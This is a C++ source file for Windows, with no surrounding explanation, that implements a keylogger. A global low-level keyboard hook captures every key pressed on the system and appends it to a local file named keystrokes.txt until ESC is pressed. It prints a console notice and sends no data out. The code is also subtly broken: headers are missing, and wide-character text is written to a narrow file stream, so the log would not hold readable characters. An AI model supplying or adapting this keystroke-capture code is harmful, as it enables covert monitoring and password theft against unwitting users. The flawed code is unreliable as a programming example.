#include <fstream>

// Declare a global or static ofstream
std::ofstream logFile;

LRESULT CALLBACK KeyboardLLProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT* keyData = (KBDLLHOOKSTRUCT*)lParam;

        BYTE keyboardState[256];
        GetKeyboardState(keyboardState);

        UINT scanCode = MapVirtualKey(keyData->vkCode, MAPVK_VK_TO_VSC);

        wchar_t buffer[5] = {0};
        int result = ToUnicode(keyData->vkCode, scanCode, keyboardState, buffer, 4, 0);

        if (result > 0) {
            // Write actual character to the already opened file
            logFile << L"Key pressed: " << buffer[0] << std::endl;
        } else {
            // Write vkCode if no char
            logFile << "Key pressed (no char): " << keyData->vkCode << std::endl;
        }
        logFile.flush();  // Optional: ensure data is written immediately
    }
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

int main() {
    logFile.open("keystrokes.txt", std::ios::out | std::ios::app);
    if (!logFile.is_open()) {
        std::cerr << "Failed to open log file!" << std::endl;
        return 1;
    }

    HHOOK keyboardHook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardLLProc, NULL, 0);
    if (keyboardHook == NULL) {
        std::cerr << "Failed to install hook!" << std::endl;
        return 1;
    }

    std::cout << "Hook installed. Press keys to log. ESC to exit." << std::endl;

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        if (msg.message == WM_KEYDOWN && msg.wParam == VK_ESCAPE) {
            break;
        }
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    UnhookWindowsHookEx(keyboardHook);
    logFile.close();

    std::cout << "Hook removed and file closed. Exiting." << std::endl;
    return 0;
}
